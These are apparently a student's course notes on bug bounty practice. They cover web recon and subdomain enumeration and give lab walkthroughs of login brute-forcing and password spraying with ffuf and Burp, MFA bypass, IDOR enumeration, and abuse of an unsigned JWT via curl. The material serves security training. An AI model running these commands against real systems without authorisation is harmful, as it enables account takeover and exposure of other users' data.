# Practical Bug Bounty

**Notes for the Practical Bug Bounty Course:**

## Topics:

1. [Introduction](#Introduction)
1. [Reconnaissance](#Reconnaissance)
1. [Authentication and Authorization Attacks](#Authentication-and-Authorization-Attacks)

<br>

## Introduction

* Web app security - best practices:

  * Regular patching & updates
  * Least privilege
  * Secure code
  * Secure data storage
  * MFA
  * Logging & monitoring
  * User training

* HTTP - stateless request-response protocol; common HTTP methods include GET, POST, PUT and DELETE

* HTTP response codes:

  * 1xx - Informational
  * 2xx - Successful
  * 3xx - Redirection
  * 4xx - Client errors
  * 5xx - Server errors

<br>

## Reconnaissance

* Fingerprinting web technologies:

  * [BuiltWith](https://builtwith.com/)
  * [Wappalyzer](https://www.wappalyzer.com/)
  * [Security Headers](https://securityheaders.com)

* Directory enumeration:

  ```shell
  ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt:FUZZ -u http://10.0.0.10/FUZZ

  dirb http://10.0.0.10
  # scans recursively by default

  # can use other tools as well like dirbuster and gobuster
  ```

* Subdomain enumeration:

  ```shell
  # we can use resources like Google or crt.sh on web
  # but they give limited results

  subfinder -d azena.com -o azena.txt
  
  assetfinder azena.com

  assetfinder azena.com | grep azena.com | sort -u > azena-subdomains.txt
  # only print unique and required subdomains

  amass enum -d azena.com >> azena-subdomains.txt

  # after gathering all subdomains
  # need to check if they are up or not
  cat azena-subdomains.txt | grep azena.com | sort -u | httprobe -prefer-https | grep https > azena-alive.txt

  mkdir azenapics

  # screenshot automation for each page
  # need to remove 'https://' string from final subdomains file for gowitness to work
  gowitness file -f azena-alive.txt -P azenapics --no-http
  ```

<br>

## Authentication and Authorization Attacks

* Brute-force attacks:

  * In Burp Suite, we can capture the login request, send it to Intruder (Ctrl+I). Then, we can select the field to be fuzzed, add the payloads (using dictionary lists) and start attack.

  * Alternatively, we can save the intercepted login request to a file (Copy to file), replace the field to be edited by FUZZ, and use ```ffuf``` for brute-forcing:

    ```shell
    ffuf -request a0x01.txt -request-proto http -w /usr/share/seclists/Passwords/xato-net-10-million-passwords-1000.txt
    # run this once and use Ctrl+C to break it

    # we can see that size for failed login is 1814, so we can filter that out

    ffuf -request a0x01.txt -request-proto http -w /usr/share/seclists/Passwords/xato-net-10-million-passwords-1000.txt -fs 1814
    # gives password
    ```

* Attacking MFA:

  * We have been given a target account and a working set of credentials.

  * After logging in with working credentials, the generated MFA token seems to be weak and can be brute-forced.

  * Another edge-case here is we can modify the username when asked for MFA token to target username and forward the request.

* Authentication challenge:

  * We only have 5 login attempts for brute-force attacks; we can use password-spraying techniques in this case.

  * Using wordlists for common usernames along with 5 common passwords, we can attempt to brute-force our way.

    ```shell
    # intercept the login request for the page
    # and copy to file

    # in file, replace the value of username with FUZZ1 and value of password with FUZZ2
    # as we need to use two fuzzing locations here, clusterbomb mode

    # run the ffuf command once without -fs flag to check size to be filtered
    # then we can run actual command

    cat /usr/share/seclists/Passwords/xato-net-10-million-passwords-10.txt
    # we can refer top 5 passwords from here

    ffuf -request a0x03.txt -request-proto http -w /usr/share/seclists/Usernames/top-usernames-shortlist.txt:FUZZ1 -w 5-common-passwords.txt:FUZZ2 -fs 3256,3376
    ```

* IDOR (Insecure Direct Object Reference):

  * Capture the request to the page in Burp Suite - now we can use Repeater and modify the value of the query parameter (from URL) to get pages for different users.

  * If we want to get the page for certain type of users, we can use Intruder to add payloads from wordlist for the query value; from the results, we can filter by length.

  * Using ```ffuf```:

    ```shell
    ffuf -u 'http://localhost/labs/e0x02.php?account=FUZZ' -w payloads.txt -mr 'admin'
    # -mr is used to filter by regex
    ```

* Broken access control:

  * We have 3 API requests given - ```POST /login.php``` to log into account, ```GET /account.php``` to get account details and ```PUT /account.php``` to update account details:

    ```shell
    curl -X POST -H "Content-Type: application/json" -d '{"username": "admin", "password": "password123"}' http://localhost/labs/api/login.php
    # log into account
    # gives JWT value

    # here JWT is flawed as token does not include signature

    curl -X GET "http://localhost/labs/api/account.php?token=<JWT>"
    # use JWT from legit account

    curl -X PUT -H "Content-Type: application/json" -d '{token: "<JWT>", username:"username", bio: "New bio information."}' http://localhost/labs/api/account.php
    # update info for user
    # if we modify JWT value and username, we can change details for other user
    ```

<br>

